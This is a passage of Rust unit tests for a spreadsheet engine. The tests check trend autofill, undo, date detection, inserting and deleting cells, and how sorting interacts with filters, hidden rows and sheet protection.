    fill(&mut s, "H1:I2", "H1:L2", "linearTrend").unwrap();
    assert_eq!(nums(&s, &across), n(&[19.0, 28.0, 37.0, 38.0, 56.0, 74.0]));
    fill(&mut s, "H1:I2", "H1:L2", "growthTrend").unwrap();
    assert_eq!(nums(&s, &across), n(&[100.0, 1000.0, 10000.0, 200.0, 2000.0, 20000.0]));
    // The sources keep their values.
    assert_eq!(nums(&s, &["A1", "A2", "B1", "B2", "H1", "I1", "H2", "I2"]), n(&[1.0, 2.0, 10.0, 20.0, 1.0, 10.0, 2.0, 20.0]));
}

#[test]
fn a_trend_fill_undoes_as_one_step() {
    let mut s = s();
    let nums = |s: &Session, cells: &[&str]| cells.iter().map(|c| v(s, c)).collect::<Vec<_>>();
    s.execute("range.setValues", json!({"range": "A1", "values": [[1, 10], [2, 20]]})).unwrap();
    s.execute("cell.set", json!({"cell": "A4", "input": "99"})).unwrap();
    s.execute("edit.autoFill", json!({"source": "A1:B2", "target": "A1:B5", "mode": "linearTrend"})).unwrap();
    assert_eq!(v(&s, "A4"), Value::Number(4.0));
    s.execute("edit.undo", json!({})).unwrap();
    // The targets are back as they were (empty, and 99 in A4), and the source is unchanged.
    assert_eq!(
        nums(&s, &["A3", "A4", "A5", "B3", "B4", "B5"]),
        [Value::Empty, Value::Number(99.0), Value::Empty, Value::Empty, Value::Empty, Value::Empty]
    );
    assert_eq!(nums(&s, &["A1", "A2", "B1", "B2"]), [Value::Number(1.0), Value::Number(2.0), Value::Number(10.0), Value::Number(20.0)]);
}

#[test]
fn only_a_number_in_a_date_format_offers_the_date_fills() {
    let mut s = s();
    let dates = |s: &Session, a: &str| crate::fill::starts_with_date(&s.doc().unwrap().wb, 0, gridcraft_core::RangeRef::parse(a).unwrap());
    s.execute("cell.set", json!({"cell": "A1", "input": "1/31/2026"})).unwrap();
    s.execute("cell.set", json!({"cell": "A2", "input": "7"})).unwrap();
    s.execute("home.numberFormat", json!({"range": "A2", "code": "0 \"days\""})).unwrap();
    s.execute("cell.set", json!({"cell": "A3", "input": "46053"})).unwrap();
    s.execute("home.numberFormat", json!({"range": "A3", "code": "YYYY-MM-DD"})).unwrap();
    s.execute("cell.set", json!({"cell": "A4", "input": "=A1"})).unwrap();
    s.execute("cell.set", json!({"cell": "A5", "input": "13:30"})).unwrap();
    assert!(dates(&s, "A1") && dates(&s, "A3"), "m/d/yyyy and YYYY-MM-DD are dates");
    assert!(!dates(&s, "A2"), "quoted text in a number format is not a date field");
    assert!(!dates(&s, "A4"), "a formula is not offered");
    assert!(!dates(&s, "A5"), "a time is not a date");
    assert!(!dates(&s, "A6"), "an empty cell is not a date");
}

#[test]
fn insert_delete_cells_adjust() {
    let formula = |s: &mut Session, a: &str| s.execute("cell.get", json!({"cell": a})).unwrap()["formula"].clone();
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[1], [2], [3], [4], [5]]})).unwrap();
    s.execute("cell.set", json!({"cell": "C1", "input": "=SUM(A1:A5)"})).unwrap();
    s.execute("cell.set", json!({"cell": "C2", "input": "=A4*10"})).unwrap();
    s.execute("cell.set", json!({"cell": "C3", "input": "=SUM(A1:B5)"})).unwrap();
    s.execute("formulas.defineName", json!({"name": "Fourth", "refersTo": "=Sheet1!$A$4"})).unwrap();
    s.execute(
        "home.conditionalFormat",
        json!({"range": "A4:A5", "rule": {"type": "cellIs", "operator": "greater", "value": "3", "preset": "redText"}}),
    )
    .unwrap();
    s.execute("data.validation", json!({"range": "A5", "type": "whole", "operator": "greater", "formula1": "0"})).unwrap();
    s.execute("insert.chart", json!({"range": "A1:A5", "type": "line"})).unwrap();
    // Insert A3 shifting down: ranges across the insertion grow, references below move.
    s.execute("home.insertCells", json!({"range": "A3", "shift": "down"})).unwrap();
    assert_eq!(formula(&mut s, "C1"), "=SUM(A1:A6)");
    assert_eq!(formula(&mut s, "C2"), "=A5*10");
    assert_eq!(formula(&mut s, "C3"), "=SUM(A1:B5)");
    assert_eq!(v(&s, "C2"), Value::Number(40.0));
    let sh = s.doc().unwrap().wb.active().unwrap().clone();
    assert_eq!(s.doc().unwrap().wb.names[0].formula, "Sheet1!$A$5");
    assert_eq!(sh.cond_formats[0].ranges[0].a1(), "A5:A6");
    assert_eq!(sh.validations[0].ranges[0].a1(), "A6");
    assert_eq!(sh.charts[0].series[0].values, "Sheet1!$A$1:$A$6");
    // Delete A5 (the 4) shifting up: references to it become #REF!, those below move up.
    s.execute("home.deleteCells", json!({"range": "A5", "shift": "up"})).unwrap();
    assert_eq!(formula(&mut s, "C1"), "=SUM(A1:A5)");
    assert_eq!(formula(&mut s, "C2"), "=#REF!*10");
    assert_eq!(s.doc().unwrap().wb.names[0].formula, "#REF!");
    assert_eq!(v(&s, "C1"), Value::Number(11.0));
    let sh = s.doc().unwrap().wb.active().unwrap().clone();
    assert_eq!(sh.cond_formats[0].ranges[0].a1(), "A5");
    assert_eq!(sh.validations[0].ranges[0].a1(), "A5");
    assert_eq!(sh.charts[0].series[0].values, "Sheet1!$A$1:$A$5");
    // Shifting right and left.
    s.execute("range.setValues", json!({"range": "E1", "values": [[1, 2, 3]]})).unwrap();
    s.execute("cell.set", json!({"cell": "E3", "input": "=G1+SUM(E1:G1)"})).unwrap();
    s.execute("home.insertCells", json!({"range": "F1", "shift": "right"})).unwrap();
    assert_eq!(formula(&mut s, "E3"), "=H1+SUM(E1:H1)");
    s.execute("home.deleteCells", json!({"range": "E1:F1", "shift": "left"})).unwrap();
    assert_eq!(formula(&mut s, "E3"), "=F1+SUM(E1:F1)");
    assert_eq!(v(&s, "E3"), Value::Number(8.0));
}

#[test]
fn sort_and_filter() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Name", "Score"], ["b", 2], ["c", 3], ["a", 1]]})).unwrap();
    s.execute("selection.set", json!({"cell": "B2"})).unwrap();
    s.execute("data.sortDescending", json!({})).unwrap();
    assert_eq!(v(&s, "A2"), Value::from("c"));
    assert_eq!(v(&s, "A1"), Value::from("Name"));
    s.execute("data.filter", json!({})).unwrap();
    let r = s.execute("data.filterBy", json!({"column": "B", "custom": {"op": ">", "value": "1"}})).unwrap();
    assert_eq!(r["hiddenRows"], 1);
}

#[test]
fn sorting_filtered_table_reapplies_filter_to_sorted_rows() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["ID", "Group", "Amount"], ["R01", "Keep", 30], ["R02", "Hide", 10], ["R03", "Keep", 20], ["R04", "Hide", 40], ["R05", "Keep", 5]]})).unwrap();
    s.execute("cell.set", json!({"cell": "E2", "input": "=SUBTOTAL(109,C2:C6)"})).unwrap();
    s.execute("cell.set", json!({"cell": "F2", "input": "=SUBTOTAL(9,C2:C6)"})).unwrap();
    s.execute("insert.table", json!({"range": "A1:C6", "header": true, "name": "Orders"})).unwrap();
    s.execute("selection.set", json!({"range": "A1"})).unwrap();
    s.execute("data.filterBy", json!({"column": "B", "values": ["Keep"]})).unwrap();

    s.execute("data.sort", json!({"range": "A1:C6", "header": true, "keys": [{"column": "C", "order": "asc"}]})).unwrap();

    let sh = s.doc().unwrap().wb.active().unwrap();
    let hidden: Vec<u32> = sh.rows.iter().filter(|(_, row)| row.hidden).map(|(row, _)| *row).collect();
    assert_eq!(hidden, vec![2, 5]);
    assert_eq!(v(&s, "E2"), Value::Number(55.0));
    assert_eq!(v(&s, "F2"), Value::Number(55.0));
}

/// A sort outside the filter range leaves rows hidden by hand inside it hidden: reapplying the
/// filter would unhide every matching row, so only a sort over the filter's rows may reapply it.
#[test]
fn sorting_elsewhere_keeps_rows_hidden_by_hand_in_filter() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["ID", "Group", "Amount"], ["R01", "Keep", 30], ["R02", "Hide", 10], ["R03", "Keep", 20], ["R04", "Hide", 40], ["R05", "Keep", 5]]})).unwrap();
    s.execute("range.setValues", json!({"range": "E1", "values": [["z"], ["x"], ["y"]]})).unwrap();
    s.execute("insert.table", json!({"range": "A1:C6", "header": true, "name": "Orders"})).unwrap();
    s.execute("selection.set", json!({"range": "A1"})).unwrap();
    s.execute("data.filterBy", json!({"column": "B", "values": ["Keep"]})).unwrap();
    s.execute("home.hideRows", json!({"rows": "4:4"})).unwrap();

    s.execute("data.sort", json!({"range": "E1:E3", "header": false, "keys": [{"column": "E", "order": "asc"}]})).unwrap();

    assert_eq!(v(&s, "E1"), Value::from("x"));
    let sh = s.doc().unwrap().wb.active().unwrap();
    let hidden: Vec<u32> = sh.rows.iter().filter(|(_, row)| row.hidden).map(|(row, _)| *row).collect();
    // Rows are 0-based: the filter hides rows 2 and 4 (Excel 3 and 5), and the row hidden by hand
    // is row 3 (Excel 4). All three stay hidden.
    assert_eq!(hidden, vec![2, 3, 4]);
}

/// Sorting only the Amount cells of a filtered table leaves the criteria column (Group) in place,
/// so no row changes its match. A row hidden by hand that still matches must stay hidden.
#[test]
fn sorting_amount_cells_keeps_rows_hidden_by_hand_in_filter() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["ID", "Group", "Amount"], ["R01", "Keep", 30], ["R02", "Hide", 10], ["R03", "Keep", 20], ["R04", "Hide", 40], ["R05", "Keep", 5]]})).unwrap();
    s.execute("insert.table", json!({"range": "A1:C6", "header": true, "name": "Orders"})).unwrap();
    s.execute("selection.set", json!({"range": "A1"})).unwrap();
    s.execute("data.filterBy", json!({"column": "B", "values": ["Keep"]})).unwrap();
    s.execute("home.hideRows", json!({"rows": "2:2"})).unwrap();

    s.execute("data.sort", json!({"range": "C2:C6", "header": false, "keys": [{"column": "C", "order": "asc"}]})).unwrap();

    let sh = s.doc().unwrap().wb.active().unwrap();
    let hidden: Vec<u32> = sh.rows.iter().filter(|(_, row)| row.hidden).map(|(row, _)| *row).collect();
    // Rows are 0-based: the filter hides rows 2 and 4 (Excel 3 and 5), and the row hidden by hand
    // is row 1 (Excel 2), which matches Keep. All three stay hidden.
    assert_eq!(hidden, vec![1, 2, 4]);
}

/// Criteria that are formulas read the sorted cells, so a sort of the whole table must reapply the
/// filter to the results after the formulas recalculate, not to the stale results before it.
#[test]
fn sorting_filtered_table_refilters_on_recalculated_formula_criteria() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["ID", "Group", "Amount"], ["R01", "", 30], ["R02", "", 10], ["R03", "", 20], ["R04", "", 40], ["R05", "", 5]]})).unwrap();
    for r in 2..=6 {
        s.execute("cell.set", json!({"cell": format!("B{r}"), "input": format!("=IF(SUM($C$2:C{r})>45,\"Keep\",\"Hide\")")})).unwrap();
    }
    s.execute("insert.table", json!({"range": "A1:C6", "header": true, "name": "Orders"})).unwrap();
    s.execute("selection.set", json!({"range": "A1"})).unwrap();
    s.execute("data.filterBy", json!({"column": "B", "values": ["Keep"]})).unwrap();

    s.execute("data.sort", json!({"range": "A1:C6", "header": true, "keys": [{"column": "C", "order": "asc"}]})).unwrap();

    let sh = s.doc().unwrap().wb.active().unwrap();
    for r in 1..=5u32 {
        let keep = sh.value(CellRef::new(r, 1)) == Value::from("Keep");
        let hidden = sh.rows.get(&r).is_some_and(|row| row.hidden);
        assert_eq!(hidden, !keep, "row {r} must follow its recalculated criteria");
    }
}

/// A file reopened from a filtered table keeps its criteria only in `Table::filter`, with no sheet
/// AutoFilter. A sort must reapply those criteria too.
#[test]
fn sorting_reopened_table_reapplies_the_table_filter() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["ID", "Group", "Amount"], ["R01", "Keep", 30], ["R02", "Hide", 10], ["R03", "Keep", 20], ["R04", "Hide", 40], ["R05", "Keep", 5]]})).unwrap();
    s.execute("insert.table", json!({"range": "A1:C6", "header": true, "name": "Orders"})).unwrap();
    {
        let sh = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap();
        sh.autofilter = None;
        sh.tables[0].filter =
            vec![(1, gridcraft_model::FilterCriterion::Values { values: vec!["Keep".into()], blanks: false, identities: Vec::new() })];
        for r in 1..=5u32 {
            sh.rows.entry(r).or_default().hidden = sh.value(CellRef::new(r, 1)) != Value::from("Keep");
        }
    }

    s.execute("data.sort", json!({"range": "A1:C6", "header": true, "keys": [{"column": "C", "order": "asc"}]})).unwrap();

    let sh = s.doc().unwrap().wb.active().unwrap();
    for r in 1..=5u32 {
        let keep = sh.value(CellRef::new(r, 1)) == Value::from("Keep");
        let hidden = sh.rows.get(&r).is_some_and(|row| row.hidden);
        assert_eq!(hidden, !keep, "row {r} must match the table criteria after the sort");
    }
}

/// A criteria column outside the sorted body can still change when its formulas read the body:
/// the sort must reapply the filter for that dependency, after the formulas recalculate.
#[test]
fn sorting_cells_a_formula_criteria_column_reads_refilters() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["ID", "Group", "Amount"], ["R01", "", 30], ["R02", "", 10], ["R03", "", 20], ["R04", "", 40], ["R05", "", 5]]})).unwrap();
    for r in 2..=6 {
        s.execute("cell.set", json!({"cell": format!("B{r}"), "input": format!("=IF(SUM($C$2:C{r})>45,\"Keep\",\"Hide\")")})).unwrap();
    }
    s.execute("insert.table", json!({"range": "A1:C6", "header": true, "name": "Orders"})).unwrap();
    s.execute("selection.set", json!({"range": "A1"})).unwrap();
    s.execute("data.filterBy", json!({"column": "B", "values": ["Keep"]})).unwrap();

    s.execute("data.sort", json!({"range": "C1:C6", "header": true, "keys": [{"column": "C", "order": "asc"}]})).unwrap();

    let sh = s.doc().unwrap().wb.active().unwrap();
    for r in 1..=5u32 {
        let keep = sh.value(CellRef::new(r, 1)) == Value::from("Keep");
        let hidden = sh.rows.get(&r).is_some_and(|row| row.hidden);
        assert_eq!(hidden, !keep, "row {r} must follow the criteria its formulas now read");
    }
}

/// A criteria formula can read cells that a sort moves below the filter's rows. Those cells are
/// outside the filter's row range, but the criteria still change, so the sort must reapply the filter.
#[test]
fn sorting_cells_below_the_filter_refilters_formula_criteria() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["ID", "Group", "Amount"], ["R01", "", 30], ["R02", "", 10], ["R03", "", 20], ["R04", "Hide", 40], ["R05", "Hide", 5]]})).unwrap();
    s.execute("range.setValues", json!({"range": "H10", "values": [[30], [10], [20]]})).unwrap();
    for (r, src) in [(2, 10), (3, 11), (4, 12)] {
        s.execute("cell.set", json!({"cell": format!("B{r}"), "input": format!("=IF(H{src}>25,\"Keep\",\"Hide\")")})).unwrap();
    }
    s.execute("insert.table", json!({"range": "A1:C6", "header": true, "name": "Orders"})).unwrap();
    s.execute("selection.set", json!({"range": "A1"})).unwrap();
    s.execute("data.filterBy", json!({"column": "B", "values": ["Keep"]})).unwrap();

    s.execute("data.sort", json!({"range": "H10:H12", "header": false, "keys": [{"column": "H", "order": "asc"}]})).unwrap();

    let sh = s.doc().unwrap().wb.active().unwrap();
    for r in 1..=5u32 {
        let keep = sh.value(CellRef::new(r, 1)) == Value::from("Keep");
        let hidden = sh.rows.get(&r).is_some_and(|row| row.hidden);
        assert_eq!(hidden, !keep, "row {r} must follow the criteria its formulas now read");
    }
}

/// A reopened table's criteria formulas can read sorted cells outside the table. The sort touches no
/// table cell, so the table's filter must still reapply once those formulas recalculate.
#[test]
fn sorting_reopened_table_refilters_on_formulas_reading_cells_outside_it() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["ID", "Group", "Amount"], ["R01", "", 30], ["R02", "", 10], ["R03", "", 20], ["R04", "Hide", 40], ["R05", "Hide", 5]]})).unwrap();
    s.execute("range.setValues", json!({"range": "H10", "values": [[30], [10], [20]]})).unwrap();
    for (r, src) in [(2, 10), (3, 11), (4, 12)] {
        s.execute("cell.set", json!({"cell": format!("B{r}"), "input": format!("=IF(H{src}>25,\"Keep\",\"Hide\")")})).unwrap();
    }
    s.execute("insert.table", json!({"range": "A1:C6", "header": true, "name": "Orders"})).unwrap();
    {
        let sh = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap();
        sh.autofilter = None;
        sh.tables[0].filter =
            vec![(1, gridcraft_model::FilterCriterion::Values { values: vec!["Keep".into()], blanks: false, identities: Vec::new() })];
        for r in 1..=5u32 {
            sh.rows.entry(r).or_default().hidden = sh.value(CellRef::new(r, 1)) != Value::from("Keep");
        }
    }

    s.execute("data.sort", json!({"range": "H10:H12", "header": false, "keys": [{"column": "H", "order": "asc"}]})).unwrap();

    let sh = s.doc().unwrap().wb.active().unwrap();
    for r in 1..=5u32 {
        let keep = sh.value(CellRef::new(r, 1)) == Value::from("Keep");
        let hidden = sh.rows.get(&r).is_some_and(|row| row.hidden);
        assert_eq!(hidden, !keep, "row {r} must follow the criteria its formulas now read");
    }
}

/// Two filtered tables on one sheet can both exclude a row. Reapplying one table after a sort must not
/// reveal a row the other table still excludes.
#[test]
fn sorting_one_table_keeps_rows_another_table_excludes() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["ID", "Group"], ["R1", "Keep"], ["R2", "Keep"]]})).unwrap();
    s.execute("range.setValues", json!({"range": "D1", "values": [["ID", "Kind"], ["R1", "x"], ["R2", "y"]]})).unwrap();
    s.execute("insert.table", json!({"range": "A1:B3", "header": true, "name": "Left"})).unwrap();
    s.execute("insert.table", json!({"range": "D1:E3", "header": true, "name": "Right"})).unwrap();
    {
        let sh = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap();
        sh.autofilter = None;
        let left = sh.tables.iter().position(|t| t.name == "Left").unwrap();
        let right = sh.tables.iter().position(|t| t.name == "Right").unwrap();
        sh.tables[left].filter =
            vec![(1, gridcraft_model::FilterCriterion::Values { values: vec!["Keep".into()], blanks: false, identities: Vec::new() })];
        sh.tables[right].filter =
            vec![(1, gridcraft_model::FilterCriterion::Values { values: vec!["x".into()], blanks: false, identities: Vec::new() })];
        // Row 2 (R2) fails the Right table's criterion, so it is hidden.
        sh.rows.entry(2).or_default().hidden = true;
    }

    s.execute("data.sort", json!({"range": "A1:B3", "header": true, "keys": [{"column": "A", "order": "desc"}]})).unwrap();

    let sh = s.doc().unwrap().wb.active().unwrap();
    assert!(sh.rows.get(&2).is_some_and(|row| row.hidden), "row 2 must stay hidden: the Right table still excludes it");
    assert!(!sh.rows.get(&1).is_some_and(|row| row.hidden), "row 1 passes both tables and must be shown");
}

/// A sheet AutoFilter and a filtered table can share a sheet (a reopened file keeps the table's
/// criteria on the table). A sort that moves the table's criteria column refilters the table too,
/// not only the sheet AutoFilter.
#[test]
fn sorting_refilters_a_table_beside_a_sheet_autofilter() {
    use gridcraft_core::RangeRef;
    use gridcraft_model::{AutoFilter, FilterCriterion};
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["ID", "Group"], ["R1", "Keep"], ["R2", "Hide"], ["R3", "Keep"]]})).unwrap();
    s.execute("range.setValues", json!({"range": "E1", "values": [["Note"], ["x"], ["x"], ["x"]]})).unwrap();
    s.execute("insert.table", json!({"range": "A1:B4", "header": true, "name": "Orders"})).unwrap();
    {
        let sh = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap();
        let note = FilterCriterion::Values { values: vec!["x".into()], blanks: false, identities: Vec::new() };
        sh.autofilter = Some(AutoFilter { range: RangeRef::parse("E1:E4").unwrap(), criteria: vec![(0, note)] });
        sh.tables[0].filter = vec![(1, FilterCriterion::Values { values: vec!["Keep".into()], blanks: false, identities: Vec::new() })];
        for r in 1..=3u32 {
            sh.rows.entry(r).or_default().hidden = sh.value(CellRef::new(r, 1)) != Value::from("Keep");
        }
    }

    s.execute("data.sort", json!({"range": "A1:B4", "header": true, "keys": [{"column": "B", "order": "asc"}]})).unwrap();

    let sh = s.doc().unwrap().wb.active().unwrap();
    for r in 1..=3u32 {
        let keep = sh.value(CellRef::new(r, 1)) == Value::from("Keep");
        assert_eq!(sh.is_row_hidden(r), !keep, "row {r} must match the table criteria after the sort");
    }
}

/// Sort and Use AutoFilter are separate protection settings. A sort on a protected sheet that allows
/// Sort but not Use AutoFilter must leave the filter's rows as they were.
#[test]
fn sorting_a_protected_sheet_without_autofilter_leaves_filter_rows_alone() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["ID", "Group"], ["R1", "Keep"], ["R2", "Hide"], ["R3", "Keep"]]})).unwrap();
    s.execute("insert.table", json!({"range": "A1:B4", "header": true, "name": "Orders"})).unwrap();
    s.execute("selection.set", json!({"range": "A1"})).unwrap();
    s.execute("data.filterBy", json!({"column": "B", "values": ["Keep"]})).unwrap();
    s.execute("home.lockCell", json!({"range": "A1:B4", "on": false})).unwrap();
    s.execute("review.protectSheet", json!({})).unwrap();
    {
        let d = s.doc_mut().unwrap();
        let mut wb = (*d.wb).clone();
        wb.sheet_mut(0).unwrap().protection.as_mut().unwrap().sort = true;
        d.wb = std::sync::Arc::new(wb);
    }

    s.execute("data.sort", json!({"range": "A1:B4", "header": true, "keys": [{"column": "B", "order": "asc"}]})).unwrap();

    let sh = s.doc().unwrap().wb.active().unwrap();
    assert!(!sh.is_row_hidden(1), "no refresh: row 1 keeps its visible state");
    assert!(sh.is_row_hidden(2), "Use AutoFilter is off, so the sort must not refilter: row 2 keeps its hidden state");
}

/// A sort that changes which rows a filter shows keeps a row hidden by hand hidden, even when the
/// filter now shows that row. The rows the filter hid still follow the sort.
#[test]
fn sorting_keeps_a_row_hidden_by_hand_when_membership_changes() {
    let mut s = s();
    s.execute(
        "range.setValues",
        json!({"range": "A1", "values": [["ID", "Group"], ["R1", "Keep"], ["R2", "Hide"], ["R3", "Keep"], ["R4", "Hide"], ["R5", "Keep"]]}),
    )
    .unwrap();
    s.execute("insert.table", json!({"range": "A1:B6", "header": true, "name": "Orders"})).unwrap();
    s.execute("selection.set", json!({"range": "A1"})).unwrap();
    s.execute("data.filterBy", json!({"column": "B", "values": ["Keep"]})).unwrap();
    // Excel row 4 is R3, which the filter shows; the user hides it by hand.
    s.execute("home.hideRows", json!({"rows": "4:4"})).unwrap();

    s.execute("data.sort", json!({"range": "A1:B6", "header": true, "keys": [{"column": "B", "order": "asc"}]})).unwrap();

    let sh = s.doc().unwrap().wb.active().unwrap();
    assert!(sh.is_row_hidden(3), "the row hidden by hand stays hidden after the sort");
    assert!(sh.is_row_hidden(1) && sh.is_row_hidden(2), "the Hide rows now sit where the filter hides them");
    assert!(!sh.is_row_hidden(4) && !sh.is_row_hidden(5), "the Keep rows the filter shows stay visible");
}

/// A criteria formula can read a sorted cell through an intermediate formula. The sort must reapply the
/// filter after the formulas recalculate, not stop at the formula's direct precedents.
#[test]
fn sorting_cells_a_criteria_formula_reads_through_another_formula_refilters() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["ID", "Group", "Amount"], ["R01", "", 30], ["R02", "", 10], ["R03", "", 20], ["R04", "", 40], ["R05", "", 5]]})).unwrap();
    for r in 2..=6 {
        s.execute("cell.set", json!({"cell": format!("D{r}"), "input": format!("=C{r}")})).unwrap();
        s.execute("cell.set", json!({"cell": format!("B{r}"), "input": format!("=IF(D{r}>25,\"Keep\",\"Hide\")")})).unwrap();
    }
    s.execute("insert.table", json!({"range": "A1:C6", "header": true, "name": "Orders"})).unwrap();
    s.execute("selection.set", json!({"range": "A1"})).unwrap();
    s.execute("data.filterBy", json!({"column": "B", "values": ["Keep"]})).unwrap();

    s.execute("data.sort", json!({"range": "C1:C6", "header": true, "keys": [{"column": "C", "order": "asc"}]})).unwrap();

    let sh = s.doc().unwrap().wb.active().unwrap();
    for r in 1..=5u32 {
        let keep = sh.value(CellRef::new(r, 1)) == Value::from("Keep");
        let hidden = sh.rows.get(&r).is_some_and(|row| row.hidden);
        assert_eq!(hidden, !keep, "row {r} must follow the criteria its chained formulas now read");
    }
}

/// A colour criterion reads styles, which a sort moves only by moving cells. A formula that reads the
/// sorted cells must not reapply a colour filter, or it would reveal a row hidden by hand.
#[test]
fn sorting_cells_a_colour_criteria_formula_reads_keeps_hidden_rows() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["ID", "Group", "Amount"], ["R01", "", 20], ["R02", "", 10]]})).unwrap();
    s.execute("cell.set", json!({"cell": "B2", "input": "=C2"})).unwrap();
    s.execute("cell.set", json!({"cell": "B3", "input": "=C3"})).unwrap();
    s.execute("home.fillColor", json!({"range": "B2:B3", "color": "#FFFF00"})).unwrap();
    s.execute("insert.table", json!({"range": "A1:C3", "header": true, "name": "Orders"})).unwrap();
    s.execute("home.hideRows", json!({"rows": "2:2"})).unwrap();
    {
        let fill = {
            let wb = &s.doc().unwrap().wb;
            wb.styles.get(wb.active().unwrap().style_id(CellRef::new(1, 1))).fill.fg
        };
        let sh = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap();
        sh.autofilter = None;
        sh.tables[0].filter = vec![(1, gridcraft_model::FilterCriterion::FillColor(fill))];
    }

    s.execute("data.sort", json!({"range": "C2:C3", "header": false, "keys": [{"column": "C", "order": "asc"}]})).unwrap();

    assert_eq!(v(&s, "B2"), Value::Number(10.0));
    let sh = s.doc().unwrap().wb.active().unwrap();
    assert!(sh.rows.get(&1).is_some_and(|row| row.hidden), "row 2 was hidden by hand and must stay hidden after a colour-filter sort");
}

/// Delete and the Clear commands on a filtered selection clear only the rows showing, as in
/// Excel (#1419); rows hidden by hand are cleared with the rest.
#[test]
fn clearing_a_filtered_selection_leaves_the_rows_the_filter_hides() {
    let mut s = s();
    let rows = [["Name", "Status"], ["John", "Active"], ["Mary", "Inactive"], ["David", "Active"], ["Sarah", "Inactive"], ["Michael", "Active"]];
    s.execute("range.setValues", json!({"range": "A1", "values": rows})).unwrap();
    s.execute("home.bold", json!({"range": "A2:A6", "on": true})).unwrap();
    s.execute("review.newNote", json!({"cell": "A3", "text": "note", "author": "Example"})).unwrap();
    s.execute("selection.set", json!({"cell": "A1"})).unwrap();
    s.execute("data.filter", json!({})).unwrap();
    s.execute("data.filterBy", json!({"column": "B", "values": ["Active"]})).unwrap();
    let bold = |s: &Session, a: &str| {
        let d = s.doc().unwrap();
        d.wb.styles.get(d.wb.active().unwrap().style_id(CellRef::parse(a).unwrap())).font.bold
    };

    s.execute("edit.clearContents", json!({"range": "A2:A6"})).unwrap();
    for a in ["A2", "A4", "A6"] {
        assert_eq!(v(&s, a), Value::Empty, "{a} shows and is cleared");
    }
    assert_eq!(v(&s, "A3"), Value::from("Mary"));
    assert_eq!(v(&s, "A5"), Value::from("Sarah"));

    s.execute("edit.clearFormats", json!({"range": "A2:A6"})).unwrap();
    assert!(!bold(&s, "A2"));
    assert!(bold(&s, "A3"), "a filtered-out row keeps its format");

    s.execute("edit.clearAll", json!({"range": "A2:B6"})).unwrap();
    assert_eq!(v(&s, "B2"), Value::Empty);
    assert_eq!(v(&s, "B3"), Value::from("Inactive"));
    assert_eq!(v(&s, "A5"), Value::from("Sarah"));
    assert!(s.doc().unwrap().wb.active().unwrap().comments.contains_key(&CellRef::parse("A3").unwrap()));

    // Without the filter, a row hidden by hand is cleared like the rows around it.
    s.execute("data.clearFilter", json!({})).unwrap();
    s.execute("home.hideRows", json!({"rows": "5:5"})).unwrap();
    s.execute("edit.clearContents", json!({"range": "A3:A5"})).unwrap();
    assert_eq!(v(&s, "A3"), Value::Empty);
    assert_eq!(v(&s, "A5"), Value::Empty);
}

/// Top 10 keeps the top or bottom N items or percent, ties at the threshold included.
#[test]
fn filter_top10_items_and_percent() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Score"], [5], [1], [9], [3], [9], [7], ["x"]]})).unwrap();
    s.execute("selection.set", json!({"cell": "A1"})).unwrap();
    s.execute("data.filter", json!({})).unwrap();
    // Top 2 items: 9, 9 (the "x" text row is hidden too).
    let r = s.execute("data.filterBy", json!({"column": "A", "top": {"count": 2}})).unwrap();
    assert_eq!(r["hiddenRows"], 5);
    // Bottom 2 items: 1, 3.
    let r = s.execute("data.filterBy", json!({"column": "A", "top": {"count": 2, "bottom": true}})).unwrap();
    assert_eq!(r["hiddenRows"], 5);
    // Top 50 percent of 6 numbers = 3 items; the threshold 7 keeps 9, 9, 7.
    let r = s.execute("data.filterBy", json!({"column": "A", "top": {"count": 50, "percent": true}})).unwrap();
    assert_eq!(r["hiddenRows"], 4);
}

/// Two Top 10 criteria on one column (possible in a native JSON file) each keep their own
/// cutoff: Top 3 and Bottom 4 of 1..5 keep 3 and 4.
#[test]
fn filter_top10_two_criteria_on_one_column() {
    use gridcraft_model::FilterCriterion;
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["N"], [1], [2], [3], [4], [5]]})).unwrap();
    s.execute("selection.set", json!({"cell": "A1"})).unwrap();
    s.execute("data.filter", json!({})).unwrap();
    let sh = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap();
    if let Some(af) = sh.autofilter.as_mut() {
        af.criteria = vec![
            (0, FilterCriterion::Top10 { bottom: false, percent: false, count: 3 }),
            (0, FilterCriterion::Top10 { bottom: true, percent: false, count: 4 }),
        ];
    }
    s.execute("data.reapply", json!({})).unwrap();
    let hidden: Vec<u32> = s.active().unwrap().wb.sheet(0).unwrap().rows.iter().filter(|(_, r)| r.hidden).map(|(k, _)| *k).collect();
    // Rows are 0-based: values 1, 2 and 5 sit on rows 1, 2 and 5.
    assert_eq!(hidden, vec![1, 2, 5]);
}

/// Turning the filter on with only the header row selected filters the data below it (#201).
#[test]
fn filter_on_a_selected_header_row_covers_the_data_below() {
    let mut s = s();
    s.execute(
        "range.setValues",
        json!({"range": "A1", "values": [["Name", "City"], ["Ana", "SP"], ["Bia", "RJ"], ["Caio", "SP"], ["Duda", "BH"], ["Eva", "RJ"]]}),
    )
